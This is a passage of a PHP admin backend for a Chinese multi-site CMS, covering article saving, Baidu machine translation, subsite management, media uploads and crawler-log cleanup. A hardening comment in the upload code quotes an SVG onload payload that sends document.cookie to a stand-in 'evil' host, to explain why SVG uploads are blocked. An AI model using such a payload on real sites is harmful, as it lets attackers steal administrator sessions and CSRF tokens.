    // v2026.09.29：多语言英文字段（仅启用非中文语言时表单才出现；仍兼容直接 POST）
    $titleEn = trim((string)($_POST['title_en'] ?? ''));
    $summaryEn = (string)($_POST['summary_en'] ?? '');
    $contentEn = (string)($_POST['content_en'] ?? '');
    // v2026.09.29：英文字段留空时自动机翻（百度翻译，结果入库持久；限流失败则留空回退中文）
    if (cms_fanyi_enabled()) {
        $__row = ['title' => $title, 'summary' => $summary, 'content' => $content,
                  'title_en' => $titleEn, 'summary_en' => $summaryEn, 'content_en' => $contentEn];
        if (cms_fanyi_fill_en($__row)) {
            $titleEn = (string)$__row['title_en'];
            $summaryEn = (string)$__row['summary_en'];
            $contentEn = (string)$__row['content_en'];
        }
    }
    $statRaw = isset($_POST['status']) ? $_POST['status'] : 'publish';
    $status = in_array($statRaw, ['draft', 'publish'], true) ? $statRaw : 'publish';
    $pinned = !empty($_POST['pinned']) ? 1 : 0;
    $kwStr = trim($_POST['keywords'] ?? '');
    $keywords = cms_json_enc(array_values(array_filter(array_map('trim', explode(',', $kwStr)))));
    $tdk = cms_json_enc(['title' => $title, 'keywords' => $kwStr, 'description' => $summary]);
    $images = cms_json_enc([]);
    // 内容类型（product/faq/page/...）与类型专属字段
    $type = (string)($_POST['type'] ?? 'news');
    if (!isset(cms_cat_types()[$type])) $type = 'news';
    $extra = [];
    if ($type === 'product') {
        $extra = [
            'price'    => trim($_POST['price'] ?? ''),
            'unit'     => trim($_POST['unit'] ?? ''),
            'specs'    => trim($_POST['specs'] ?? ''),
            'specs_en' => trim($_POST['specs_en'] ?? ''),
            'gallery'  => trim($_POST['gallery'] ?? ''),
        ];
    } elseif ($type === 'page') {
        $slug = slugify_cn($_POST['page_slug'] ?? '');
        if ($slug === '') $slug = $id > 0 ? 'p' . $id : 'p' . substr(md5($title . microtime()), 0, 6);
        $extra = ['slug' => $slug];
    }
    $extraJson = cms_json_enc($extra);
    // ext_id 有唯一索引 UNIQUE(site_id, ext_id)：后台新建必须给唯一值，否则第二条内容会撞 (site_id, '') 保存失败
    $extId = trim((string)($_POST['ext_id'] ?? ''));
    if ($extId === '') $extId = 'admin-' . substr(md5($title . microtime(true) . mt_rand(1000, 999999)), 0, 16);
    if ($title !== '') {
        // 单页路径唯一化 + 详情URL回写（新建/编辑共用；$xextra 按引用传，页面 slug 唯一化后回写 extra）
        $dkFixUrl = function ($nid, &$xextra) use ($pdo, $categoryId, $type) {
            if ($type === 'page') {
                $slug = (string)$xextra['slug'];
                $base = $slug; $n = 2;
                $chk = $pdo->prepare('SELECT id FROM articles WHERE url=? AND id<>? LIMIT 1');
                while (true) {
                    $chk->execute([cms_page_url($slug), $nid]);
                    if (!$chk->fetch()) break;
                    $slug = $base . '-' . $n++;
                }
                if ($slug !== $base) {
                    $xextra['slug'] = $slug;
                    $pdo->prepare('UPDATE articles SET extra=? WHERE id=?')->execute([cms_json_enc($xextra), $nid]);
                }
            }
            $pdo->prepare('UPDATE articles SET url=? WHERE id=?')->execute([cms_content_url($nid, $categoryId, $type, $xextra), $nid]);
        };
        if ($id) {
            // 编辑：站点选「全部站点(0)」时保持原站点不变，只更新内容
            if ($siteId > 0) {
                $pdo->prepare('UPDATE articles SET site_id=?,category_id=?,type=?,extra=?,title=?,content=?,summary=?,cover=?,title_en=?,summary_en=?,content_en=?,keywords=?,tdk=?,images=?,status=?,pinned=?,ext_id=IF(ext_id=\'\', ?, ext_id) WHERE id=?')
                    ->execute([$siteId, $categoryId, $type, $extraJson, $title, $content, $summary, $cover, $titleEn, $summaryEn, $contentEn, $keywords, $tdk, $images, $status, $pinned, $extId, $id]);
            } else {
                $pdo->prepare('UPDATE articles SET category_id=?,type=?,extra=?,title=?,content=?,summary=?,cover=?,title_en=?,summary_en=?,content_en=?,keywords=?,tdk=?,images=?,status=?,pinned=?,ext_id=IF(ext_id=\'\', ?, ext_id) WHERE id=?')
                    ->execute([$categoryId, $type, $extraJson, $title, $content, $summary, $cover, $titleEn, $summaryEn, $contentEn, $keywords, $tdk, $images, $status, $pinned, $extId, $id]);
            }
            $dkFixUrl($id, $extra);
        } else {
            // v2026.09.18 站群继承：内容只在「主站（内容源站）」存一份，所有子站按继承链共享显示。
            //   旧实现会为每个站点各插一条（N 个站点 × M 篇文章 = N×M 行，数据爆炸且改一处要改 N 处），
            //   现改为：不选站点 → 只写主站一条；选了站点 → 只写该站一条（其下级子站同样可见）。
            if ($siteId > 0) {
                $targetSiteIds = [$siteId];
            } else {
                $mainId = cms_main_site_id();
                if ($mainId <= 0) {
                    // 兜底：找不到主站（异常老库）时退化为写第一个站点
                    $mainId = intval($pdo->query('SELECT id FROM sites ORDER BY id LIMIT 1')->fetchColumn());
                }
                $targetSiteIds = $mainId > 0 ? [$mainId] : [];
            }
            $insSt = $pdo->prepare('INSERT INTO articles (site_id,category_id,type,extra,ext_id,title,content,summary,cover,title_en,summary_en,content_en,keywords,tdk,images,status,pinned) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)');
            foreach ($targetSiteIds as $sid) {
                $insSt->execute([$sid, $categoryId, $type, $extraJson, $extId, $title, $content, $summary, $cover, $titleEn, $summaryEn, $contentEn, $keywords, $tdk, $images, $status, $pinned]);
                $nid = intval($pdo->lastInsertId());
                $dkFixUrl($nid, $extra);
            }
            $id = $nid ?? 0;
        }
        // v2026.09.19：后台发布/更新后同样主动推送给搜索平台
        try {
            $pushId = intval($id ?: ($nid ?? 0));
            if ($pushId > 0) {
                $stP = $pdo->prepare('SELECT url FROM articles WHERE id=? LIMIT 1');
                $stP->execute([$pushId]);
                $uP = trim((string)$stP->fetchColumn());
                if ($uP !== '') cms_push_urls([$uP]);
            }
        } catch (Exception $e) {}
    }
    cms_home_cache_clear(); // 2026-12-09：后台发布/更新后让首页静态缓存立即失效
    header('Location: admin.php?page=' . dk_type_page($type) . '&ok=1'); exit;
}
// v2026.09.29：批量补翻缺失的英文内容（百度翻译 QPS=1：每次请求处理 2 篇，前端 JS 循环调用直到清零）
if (isset($_GET['do']) && $_GET['do'] === 'fanyi_batch') {
    header('Content-Type: application/json; charset=utf-8');
    if (empty($_SESSION['admin']) || !hash_equals(csrf_token(), (string)($_GET['csrf'] ?? ''))) {
        echo json_encode(['ok' => false, 'msg' => '权限校验失败，请刷新页面重试']); exit;
    }
    if (!cms_fanyi_enabled()) { echo json_encode(['ok' => false, 'msg' => '站点未启用英文，或翻译凭据未配置（fanyi_config.php）']); exit; }
    $ids = $pdo->query("SELECT id FROM articles WHERE title_en='' AND title<>'' ORDER BY id DESC LIMIT 2")->fetchAll(PDO::FETCH_COLUMN);
    $done = 0;
    foreach ($ids as $_fid) {
        $st = $pdo->prepare('SELECT id,title,summary,content,title_en,summary_en,content_en FROM articles WHERE id=? LIMIT 1');
        $st->execute([intval($_fid)]);
        $row = $st->fetch();
        if (!$row) continue;
        if (cms_fanyi_fill_en($row)) {
            $pdo->prepare('UPDATE articles SET title_en=?,summary_en=?,content_en=? WHERE id=?')
                ->execute([(string)$row['title_en'], (string)$row['summary_en'], (string)$row['content_en'], intval($_fid)]);
            $done++;
        } else {
            // 翻译失败（限流/超时）：title_en 原样填中文标题占位，避免死循环重复处理；
            // summary_en/content_en 保持为空，前台继续回退中文，不影响显示
            $pdo->prepare("UPDATE articles SET title_en=title WHERE id=? AND title_en=''")->execute([intval($_fid)]);
        }
    }
    $remaining = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title_en='' AND title<>''")->fetchColumn());
    // v2026.09.29：附带全量统计，前端实时刷新进度条
    $__tTotal = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title<>'' AND type<>'page'")->fetchColumn());
    $__tDone = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title_en<>'' AND title_en<>title AND title<>''")->fetchColumn());
    $__tSkip = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title_en<>'' AND title_en=title")->fetchColumn());
    echo json_encode(['ok' => true, 'done' => $done, 'remaining' => $remaining,
        'stats' => ['total' => $__tTotal, 'translated' => $__tDone, 'skipped' => $__tSkip,
                    'todo' => max(0, $__tTotal - $__tDone - $__tSkip)]]);
    exit;
}
// v2026.09.30：批量翻译「栏目名 / 站点名 / 友链名」。
// 背景：此前只有文章有英文，导航、面包屑、站点名、友链切英文后仍是中文；这些名称散落在三张表，
// 逐个加后台输入框成本高，先提供一键机翻（翻译结果仍可在各自的编辑表单里手工改）。
if (isset($_GET['do']) && $_GET['do'] === 'fanyi_meta') {
    header('Content-Type: application/json; charset=utf-8');
    if (empty($_SESSION['admin']) || !hash_equals(csrf_token(), (string)($_GET['csrf'] ?? ''))) {
        echo json_encode(['ok' => false, 'msg' => '权限校验失败，请刷新页面重试']); exit;
    }
    if (!cms_fanyi_enabled()) { echo json_encode(['ok' => false, 'msg' => '站点未启用英文，或翻译凭据未配置']); exit; }
    $done = 0; $remaining = 0;
    // 每轮最多 3 条（百度翻译 QPS=1），按 栏目名 → 站点名 → 友链名 的顺序补齐
    $tables = [
        ['categories', 'id', 'name'],
        ['sites', 'id', 'name'],
        ['friend_links', 'id', 'name'],
    ];
    foreach ($tables as $tb) {
        if ($done >= 3) break;
        list($table, $pk, $col) = $tb;
        try {
            $st = $pdo->query('SELECT ' . $pk . ',' . $col . ',' . $col . '_en FROM ' . $table . " WHERE " . $col . "_en='' AND " . $col . "<>'' ORDER BY " . $pk . ' LIMIT ' . (3 - $done));
            foreach ($st->fetchAll() as $r) {
                $t = cms_fanyi_text((string)$r[$col]);
                if ($t === '') $t = (string)$r[$col];   // 失败用中文占位，避免死循环重复处理
                $pdo->prepare('UPDATE ' . $table . ' SET ' . $col . '_en=? WHERE ' . $pk . '=?')->execute([$t, intval($r[$pk])]);
                $done++;
            }
        } catch (Exception $e) {}
    }
    try {
        foreach ($tables as $tb) {
            list($table, $pk, $col) = $tb;
            $remaining += intval($pdo->query('SELECT COUNT(*) FROM ' . $table . " WHERE " . $col . "_en='' AND " . $col . "<>''")->fetchColumn());
        }
    } catch (Exception $e) { $remaining = 0; }
    echo json_encode(['ok' => true, 'done' => $done, 'remaining' => $remaining]);
    exit;
}
if (isset($_GET['del_article'])) {
    $back = in_array($_GET['back'] ?? '', ['articles', 'products', 'faqs', 'pages'], true) ? $_GET['back'] : 'articles';
    $pdo->prepare('DELETE FROM articles WHERE id=?')->execute([intval($_GET['del_article'])]);
    cms_home_cache_clear(); // 2026-12-09
    header('Location: admin.php?page=' . $back); exit;
}
// 置顶 / 取消置顶（切换）
if (isset($_GET['pin_article'])) {
    $back = in_array($_GET['back'] ?? '', ['articles', 'products', 'faqs', 'pages'], true) ? $_GET['back'] : 'articles';
    $pdo->prepare('UPDATE articles SET pinned=1-pinned WHERE id=?')->execute([intval($_GET['pin_article'])]);
    cms_home_cache_clear(); // 2026-12-09
    header('Location: admin.php?page=' . $back); exit;
}
// v2026.09.22：启用 / 停用（publish ⇄ draft 切换）——不删除内容，只控制前台显隐
// （前台列表/详情都只显示 status='publish'，停用后前台立即隐藏，恢复启用立即可见）
if (isset($_GET['toggle_art'])) {
    $back = in_array($_GET['back'] ?? '', ['articles', 'products', 'faqs', 'pages'], true) ? $_GET['back'] : 'products';
    $pdo->prepare("UPDATE articles SET status=IF(status='publish','draft','publish') WHERE id=?")->execute([intval($_GET['toggle_art'])]);
    cms_home_cache_clear(); // 2026-12-09
    header('Location: admin.php?page=' . $back); exit;
}
if (isset($_POST['save_site'])) {
    $parentId = intval($_POST['parent_id'] ?? 0);
    $level = $_POST['level'] ?? 'main';
    $name = $_POST['name'] ?? '';
    $nameEn = trim($_POST['name_en'] ?? '');
    $slug = $_POST['slug'] ?? '';
    $domain = $_POST['domain'] ?? '';
    $template = preg_replace('/[^a-z0-9_]/i', '', $_POST['template'] ?? 'default') ?: 'default';
    $vars = isset($_POST['vars']) ? trim($_POST['vars']) : '{}';
    if (json_decode($vars) === null) $vars = '{}';
    // v2026.09.18 站群继承：inherit=1 表示本站共享父站内容（默认开）；0=本站独立内容
    $inherit = isset($_POST['inherit']) && intval($_POST['inherit']) === 0 ? 0 : 1;
    if (!empty($_POST['id'])) {
        $pdo->prepare('UPDATE sites SET parent_id=?,level=?,name=?,name_en=?,slug=?,domain=?,vars=?,template=?,inherit=? WHERE id=?')
            ->execute([$parentId, $level, $name, $nameEn, $slug, $domain, $vars, $template, $inherit, intval($_POST['id'])]);
        header('Location: admin.php?page=sites&ok=1'); exit;
    }
    $pdo->prepare('INSERT INTO sites (parent_id,level,name,name_en,slug,domain,vars,template,inherit) VALUES (?,?,?,?,?,?,?,?,?)')
        ->execute([$parentId, $level, $name, $nameEn, $slug, $domain, $vars, $template, $inherit]);
    header('Location: admin.php?page=sites&ok=1'); exit;
}
if (isset($_GET['del_site'])) {
    $pdo->prepare('DELETE FROM sites WHERE id=?')->execute([intval($_GET['del_site'])]);
    header('Location: admin.php?page=sites'); exit;
}
// v2026.09.18 站群继承：清理历史「每站一份」造成的重复内容。
// 按「标题+正文」哈希分组，每组保留一条（优先保留主站那条，否则保留 id 最小的），其余删除。
if (isset($_GET['cleanup_dup'])) {
    // 性能说明：不能写成 WHERE MD5(字段)=? 逐组删除（无法走索引 → 每组一次全表扫描）。
    // 改为「一次全表扫描收集 hash→ids」+「按主键 id 分批 DELETE」，大表也只扫一遍。
    $mainId = cms_main_site_id();
    $removed = 0;
    try {
        $rows = $pdo->query("SELECT id, site_id, MD5(CONCAT(IFNULL(title,''), IFNULL(content,''))) AS h FROM articles ORDER BY id")->fetchAll();
        $byHash = [];
        foreach ($rows as $r) { $byHash[$r['h']][] = [(int)$r['id'], (int)$r['site_id']]; }
        $delIds = [];
        foreach ($byHash as $h => $list) {
            if (count($list) < 2) continue;
            $keep = 0;
            // 优先保留主站那条，其次保留最早一条
            foreach ($list as $it) { if ($it[1] === $mainId) { $keep = $it[0]; break; } }
            if ($keep === 0) $keep = $list[0][0];
            foreach ($list as $it) { if ($it[0] !== $keep) $delIds[] = $it[0]; }
        }
        unset($rows, $byHash);
        // 分批按主键删除，避免单条 SQL 过长
        foreach (array_chunk($delIds, 500) as $chunk) {
            $in = implode(',', array_fill(0, count($chunk), '?'));
            $st = $pdo->prepare('DELETE FROM articles WHERE id IN (' . $in . ')');
            $st->execute($chunk);
            $removed += $st->rowCount();
        }
    } catch (Exception $e) {}
    cms_home_cache_clear(); // 2026-12-09
    header('Location: admin.php?page=sites&dup_ok=' . $removed); exit;
}
// 清理分站名：把「吉林省 白山市 靖宇县」这类带空格的站点名规范化为末级地名「靖宇县」
if (isset($_GET['cleanup_names'])) {
    $n = 0;
    try {
        $st = $pdo->query("SELECT id, name, vars FROM sites WHERE name LIKE '% %'");
        foreach ($st->fetchAll() as $r) {
            $p = cms_site_name_parts((string)$r['name']);
            $new = $p['dist'] !== '' ? $p['dist'] : ($p['city'] !== '' ? $p['city'] : (string)$r['name']);
            if ($new === (string)$r['name']) continue;
            $jv = json_decode((string)($r['vars'] ?? ''), true);
            if (!is_array($jv)) $jv = [];
            if ($p['prov'] !== '') $jv['province'] = $p['prov'];
            if ($p['city'] !== '') $jv['city'] = $p['city'];
            if ($p['dist'] !== '') $jv['district'] = $p['dist'];
            $geo = trim(($p['prov'] !== '' ? $p['prov'] . ' ' : '') . $p['city']);
            if ($geo !== '') $jv['geo_key'] = $geo;
            $pdo->prepare('UPDATE sites SET name=?, vars=? WHERE id=?')->execute([$new, json_encode($jv, JSON_UNESCAPED_UNICODE), intval($r['id'])]);
            $n++;
        }
    } catch (Exception $e) {}
    header('Location: admin.php?page=sites&names_ok=' . $n); exit;
}
// 批量创建城市分站（GEO）：每行「城市名,拼音路径名」
if (isset($_POST['batch_cities'])) {
    $parentId = intval($_POST['parent_id'] ?? 1);
    $level = in_array($_POST['level'] ?? 'city', ['province', 'city', 'district']) ? $_POST['level'] : 'city';
    $lines = preg_split('/[\r\n]+/', trim($_POST['cities'] ?? ''));
    $created = 0; $n = 0;
    foreach ($lines as $ln) {
        $ln = trim($ln);
        if ($ln === '') continue;
        $n++;
        $parts = array_map('trim', explode(',', $ln));
        $cname = $parts[0] ?? '';
        $cslug = slugify_cn($parts[1] ?? '');
        if ($cname === '') continue;
        if ($cslug === '') $cslug = 'c' . $parentId . '-' . $n;
        $st = $pdo->prepare('SELECT id FROM sites WHERE slug=? LIMIT 1');
        $st->execute([$cslug]);
        if ($st->fetch()) $cslug .= '-' . substr(md5($cname . microtime()), 0, 4);
        $pdo->prepare('INSERT INTO sites (parent_id,level,name,slug,template) VALUES (?,?,?,?,?)')->execute([$parentId, $level, $cname, $cslug, 'default']);
        $created++;
    }
    header('Location: admin.php?page=sites-cities&city_ok=' . $created); exit;
}
// 按泛域前缀批量建站：每行「前缀」或「前缀,分站名称」——slug=前缀，并写入绑定域名 前缀.根域
if (isset($_POST['batch_prefix'])) {
    $parentId = intval($_POST['p_parent'] ?? 1);
    $level = in_array($_POST['p_level'] ?? 'city', ['province', 'city', 'district']) ? $_POST['p_level'] : 'city';
    $root = defined('CMS_ROOT_DOMAIN') ? CMS_ROOT_DOMAIN : '';
    $root = strtolower(trim($root ?: (parse_url(cms_config_base_url(), PHP_URL_HOST) ?: ''), '/'));
    if (substr($root, 0, 4) === 'www.') $root = substr($root, 4);
    $lines = preg_split('/[\r\n]+/', trim($_POST['prefixes'] ?? ''));
    $created = 0; $skipped = 0;
    foreach ($lines as $ln) {
        $ln = trim($ln);
        if ($ln === '') continue;
        $parts = array_map('trim', explode(',', $ln));
        $slug = strtolower(trim(preg_replace('/[^A-Za-z0-9\-_]+/', '-', $parts[0] ?? ''), '-'));
        if ($slug === '') { $skipped++; continue; }
        $name = $parts[1] ?? '';
        if ($name === '') $name = $slug;
        $st = $pdo->prepare('SELECT id FROM sites WHERE slug=? LIMIT 1');
        $st->execute([$slug]);
        if ($st->fetch()) { $skipped++; continue; }
        $domain = ($root !== '') ? ($slug . '.' . $root) : '';
        $pdo->prepare('INSERT INTO sites (parent_id,level,name,slug,domain,template) VALUES (?,?,?,?,?,?)')
            ->execute([$parentId, $level, $name, $slug, $domain, 'default']);
        $created++;
    }
    header('Location: admin.php?page=sites-cities&prefix_ok=' . $created . '&prefix_skip=' . $skipped); exit;
}
// ---- 素材库（分组 CRUD / 上传素材 / 链接添加 / 删除素材）----
if (isset($_POST['save_matg'])) {
    $id = intval($_POST['matg_id'] ?? 0);
    $name = trim($_POST['matg_name'] ?? '');
    if ($name !== '') {
        if ($id) $pdo->prepare('UPDATE material_groups SET name=? WHERE id=?')->execute([$name, $id]);
        else $pdo->prepare('INSERT INTO material_groups (name) VALUES (?)')->execute([$name]);
    }
    header('Location: admin.php?page=materials-groups&ok=1'); exit;
}
if (isset($_GET['del_matg'])) {
    $gid = intval($_GET['del_matg']);
    $st = $pdo->prepare('SELECT id FROM materials WHERE group_id=?');
    $st->execute([$gid]);
    foreach ($st->fetchAll(PDO::FETCH_COLUMN) as $mid) { dk_delete_material($pdo, $mid); }
    $pdo->prepare('DELETE FROM material_groups WHERE id=?')->execute([$gid]);
    header('Location: admin.php?page=materials-groups'); exit;
}
// v2026.09.19：素材批量删除 / 批量移动分组
if (isset($_POST['mat_bulk'])) {
    $ids = [];
    if (isset($_POST['mids']) && is_array($_POST['mids'])) {
        foreach ($_POST['mids'] as $v) { $x = intval($v); if ($x > 0) $ids[] = $x; }
    }
    $back = 'admin.php?page=materials&g=' . intval($_POST['g'] ?? 0);
    if (!$ids) { header('Location: ' . $back . '&bulk_none=1'); exit; }
    $in = implode(',', array_fill(0, count($ids), '?'));
    $act = (string)($_POST['mat_bulk'] ?? '');
    if ($act === 'del') {
        $done = 0; $files = 0; $kept = 0;
        foreach ($ids as $mid) {
            $r = dk_delete_material($pdo, $mid);
            if ($r['ok']) $done++;
            if ($r['file']) $files++;
            if ($r['inUse']) $kept++;
        }
        header('Location: ' . $back . '&bulk_del=' . $done . '&bulk_file=' . $files . '&bulk_kept=' . $kept); exit;
    }
    if ($act === 'move') {
        $gid = intval($_POST['move_gid'] ?? 0);
        if ($gid > 0) {
            $st = $pdo->prepare('SELECT COUNT(*) FROM material_groups WHERE id=?');
            $st->execute([$gid]);
            if (!$st->fetchColumn()) { header('Location: ' . $back . '&bulk_err=1'); exit; }
        }
        $st = $pdo->prepare('UPDATE materials SET group_id=? WHERE id IN (' . $in . ')');
        $st->execute(array_merge([$gid], $ids));
        header('Location: ' . $back . '&bulk_move=' . $st->rowCount()); exit;
    }
    header('Location: ' . $back); exit;
}
if (isset($_GET['del_mat'])) {
    $g = intval($_GET['g'] ?? 0);
    $r = dk_delete_material($pdo, intval($_GET['del_mat']));
    $loc = 'admin.php?page=materials' . ($g > 0 ? '&g=' . $g : '');
    if ($r['file']) $loc .= '&mat_filedel=1';
    if ($r['inUse']) $loc .= '&mat_kept=1';
    header('Location: ' . $loc); exit;
}
if (isset($_GET['clean_dup_mat'])) {
    $g = intval($_GET['g'] ?? 0);
    $map = dk_material_duplicates($pdo, $g);
    $extras = []; $files = 0; $kept = 0;
    foreach ($map as $arr) {
        foreach (array_slice($arr, 1) as $row) {
            $r = dk_delete_material($pdo, intval($row['id']));
            if ($r['ok']) $extras[] = intval($row['id']);
            if ($r['file']) $files++;
            if ($r['inUse']) $kept++;
        }
    }
    $loc = 'admin.php?page=materials&g=' . $g . '&dup_clean=' . count($extras) . '&dup_file=' . $files . '&dup_kept=' . $kept;
    header('Location: ' . $loc); exit;
}
if (isset($_POST['mat_upload'])) {
    $gid = intval($_POST['group_id'] ?? 0);
    $dir = __DIR__ . '/uploads';
    if (!is_dir($dir)) @mkdir($dir, 0755, true);
    $ok = 0; $fail = 0;
    // v5.28.77 安全加固：① **移除 svg**——SVG 以 image/svg+xml 从**同源** /uploads/xxx.svg 直接回显，
    //   `<svg onload="fetch('//evil/'+document.cookie)">` 会执行JS，可窃取管理员 PHPSESSID 与 CSRF token
    //   （存储型 XSS 直打后台）；② 补真实图片校验（原来只看扩展名，改名伪装即可绕过）；
    //   ③ 补单文件体积上限（原来无限制，可批量传超大文件打满磁盘）。
    $allow = ['jpg', 'jpeg', 'png', 'gif', 'webp', 'bmp'];
    $allowMime = ['image/jpeg', 'image/png', 'image/gif', 'image/webp', 'image/bmp', 'image/x-ms-bmp'];
    $dkMaxBytes = 8 * 1024 * 1024;   // 单张上限 8MB
    $dkImgOk = function ($tmp) use ($allowMime, $dkMaxBytes) {
        try {
            if (!is_file($tmp) || filesize($tmp) > $dkMaxBytes) return false;
            $fi = @getimagesize($tmp);          // 不是真图片直接 false（挡掉伪装成图片的脚本）
            if ($fi === false) return false;
            $mime = isset($fi['mime']) ? strtolower($fi['mime']) : '';
            return in_array($mime, $allowMime, true);
        } catch (Exception $e) { return false; }
    };
    if (!empty($_FILES['files']) && is_array($_FILES['files']['name'])) {
        $n = count($_FILES['files']['name']);
        for ($i = 0; $i < $n; $i++) {
            if (($_FILES['files']['error'][$i] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) { $fail++; continue; }
            $tmp = $_FILES['files']['tmp_name'][$i];
            $orig = (string)$_FILES['files']['name'][$i];
            $ext = strtolower(pathinfo($orig, PATHINFO_EXTENSION));
            if (!in_array($ext, $allow, true) || !@is_uploaded_file($tmp) || !$dkImgOk($tmp)) { $fail++; continue; }
            $base = 'mat_' . date('YmdHis') . '_' . substr(md5($orig . microtime() . mt_rand()), 0, 8) . '.' . $ext;
            if (!@move_uploaded_file($tmp, $dir . '/' . $base)) { $fail++; continue; }
            $url = rtrim(cms_config_base_url(), '/') . '/uploads/' . $base;
            $nm = pathinfo($orig, PATHINFO_FILENAME);
            $pdo->prepare('INSERT INTO materials (group_id,name,url,source) VALUES (?,?,?,?)')
                ->execute([$gid, mb_substr($nm, 0, 200), $url, 'cms']);
            $ok++;
        }
    }
    header('Location: admin.php?page=materials-add&g=' . $gid . '&up_ok=' . $ok . '&up_fail=' . $fail); exit;
}
if (isset($_POST['mat_add_url'])) {
    $gid = intval($_POST['group_id'] ?? 0);
    $lines = preg_split('/[\r\n]+/', trim($_POST['urls'] ?? ''));
    $ok = 0; $skip = 0;
    $existing = [];
    $existSt = $pdo->prepare('SELECT url FROM materials WHERE group_id=?');
    $existSt->execute([$gid]);
    foreach ($existSt->fetchAll(PDO::FETCH_COLUMN) as $oldUrl) {
        $k = dk_mat_url_key($oldUrl);
        if ($k !== '') $existing[$k] = 1;
    }
    $ins = $pdo->prepare('INSERT INTO materials (group_id,name,url,source) VALUES (?,?,?,?)');
    foreach ($lines as $ln) {
        $ln = trim($ln);
        if ($ln === '') continue;
        $name = ''; $url = $ln;
        if (strpos($ln, ',') !== false) {
            $parts = array_map('trim', explode(',', $ln, 2));
            if (preg_match('#^https?://#i', $parts[1] ?? '')) { $name = $parts[0]; $url = $parts[1]; }
        }
        if (!preg_match('#^https?://#i', $url)) { $skip++; continue; }
        if ($name === '') { $pp = parse_url($url, PHP_URL_PATH); $name = $pp ? basename($pp) : $url; }
        $matKey = dk_mat_url_key($url);
        if ($matKey !== '' && isset($existing[$matKey])) { $skip++; continue; }
        $ins->execute([$gid, mb_substr($name, 0, 200), $url, 'cms']);
        if ($matKey !== '') $existing[$matKey] = 1;
        $ok++;
    }
    header('Location: admin.php?page=materials-add&g=' . $gid . '&url_ok=' . $ok . '&url_skip=' . $skip); exit;
}

// ---- 主动 API 推送：首页 + 新闻列表页（首页长期不收录时手动提交一次）----
if (isset($_GET['push_home'])) {
    $__pb = rtrim(cms_base_url(), '/');
    cms_push_urls([$__pb . '/', $__pb . '/news']);
    header('Location: admin.php?page=settings-seo&pushed=1'); exit;
}
// ---- 爬虫日志：清空 ----
if (isset($_GET['clear_crawlers'])) {
    $cv = (string)$_GET['clear_crawlers'];
    $ck = in_array($cv, ['ai', 'human'], true) ? $cv : 'search';
    // v2026.11.28：清空明细前先归档总数与来源分布，避免「清空」把历史统计一起清掉
    if (function_exists('cms_crawler_archive_scope')) cms_crawler_archive_scope($pdo, 'kind=?', [$ck]);
    $pdo->prepare('DELETE FROM crawler_logs WHERE kind=?')->execute([$ck]);
    $back = ($ck === 'human') ? 'visits' : (($ck === 'ai') ? 'crawlers-ai' : 'crawlers');
    header('Location: admin.php?page=' . $back); exit;
}
// ---- 真实访问记录：按 UA 规则回溯清理历史遗留的采集/蜘蛛垃圾（早年写入时未过滤、被误记为真人）----
if (isset($_GET['cleanup_bots'])) {
    // 与 lib.php cms_log_crawler 的拦截规则保持一致
    $rx = '/(bot|crawl|spider|slurp|curl|wget|python|java\/|okhttp|go-http-client|httpclient|scrapy|headless|phantomjs|puppeteer|playwright|selenium|axios|node-fetch|libwww|monitor|uptime|pingdom|semrush|ahrefs|mj12bot|dotbot|petalbot|dataforseo|bytespider|python-requests|winhttp|powershell|facebookexternalhit|embedly|quora|vkshare|slack|telegram|whatsapp|discord)/i';
    $uas = $pdo->query("SELECT DISTINCT ua FROM crawler_logs WHERE kind='human'")->fetchAll(PDO::FETCH_COLUMN);
    $kill = [];
    foreach ($uas as $u) { if (preg_match($rx, (string)$u) === 1) $kill[] = $u; }
    $n = 0;
    try {
        foreach (array_chunk($kill, 200) as $chunk) {
            $ph = implode(',', array_fill(0, count($chunk), '?'));
            $st = $pdo->prepare("DELETE FROM crawler_logs WHERE kind='human' AND ua IN ($ph)");
            $st->execute($chunk);
            $n += $st->rowCount();
        }
    } catch (Exception $e) {}
    header('Location: admin.php?page=visits&cleaned=' . $n); exit;
}
// ---- 友情链接 ----
if (isset($_POST['save_friend'])) {
    $name = trim($_POST['fname'] ?? ''); $url = trim($_POST['furl'] ?? '');
    if ($name !== '' && $url !== '') $pdo->prepare('INSERT INTO friend_links (site_id,name,url) VALUES (?,?,?)')->execute([intval($_POST['fsite'] ?? 0), $name, $url]);
    header('Location: admin.php?page=friends'); exit;
}
if (isset($_GET['del_friend'])) {
    $pdo->prepare('DELETE FROM friend_links WHERE id=?')->execute([intval($_GET['del_friend'])]);
    header('Location: admin.php?page=friends'); exit;
}
if (isset($_POST['batch_friend_sites'])) {
    $rows = $pdo->query("SELECT id,name,slug FROM sites WHERE slug<>'main' ORDER BY id")->fetchAll();
    $n = 0; $chk = $pdo->prepare('SELECT id FROM friend_links WHERE url=? LIMIT 1');
    foreach ($rows as $r) {
        $u = cms_site_url($r);
        $chk->execute([$u]);
        if ($chk->fetch()) continue;
        $pdo->prepare('INSERT INTO friend_links (site_id,name,url) VALUES (0,?,?)')->execute([$r['name'], $u]);
        $n++;
    }
    header('Location: admin.php?page=friends&added=' . $n); exit;
}
if (isset($_POST['add_friend_site'])) {
    $sid = intval($_POST['pick_site'] ?? 0);
    if ($sid) {
        $st = $pdo->prepare('SELECT name,slug FROM sites WHERE id=?'); $st->execute([$sid]);
        if ($r = $st->fetch()) {
            $u = cms_site_url($r);
            $chk = $pdo->prepare('SELECT id FROM friend_links WHERE url=? LIMIT 1'); $chk->execute([$u]);
            if (!$chk->fetch()) $pdo->prepare('INSERT INTO friend_links (site_id,name,url) VALUES (0,?,?)')->execute([$r['name'], $u]);
        }
    }
    header('Location: admin.php?page=friends'); exit;
}
// 按地区批量加入友链
if (isset($_POST['batch_friend_regions'])) {
    $names = [];
    foreach (preg_split('/[\r\n]+/', trim($_POST['friend_regions'] ?? '')) as $ln) {
        $ln = trim($ln); if ($ln !== '') $names[] = $ln;
    }
    $matched = 0; $n = 0;
    if ($names) {
        // 分站名多为「省 市 区」组合（如 北京市 北京市 西城区），必须按「包含关键词」匹配，全等会全部落空
        $all = $pdo->query("SELECT id,name,slug FROM sites WHERE slug<>'main' ORDER BY id")->fetchAll();
        $chk = $pdo->prepare('SELECT id FROM friend_links WHERE url=? LIMIT 1');
        $done = [];
        foreach ($names as $nm) {
            foreach ($all as $r) {
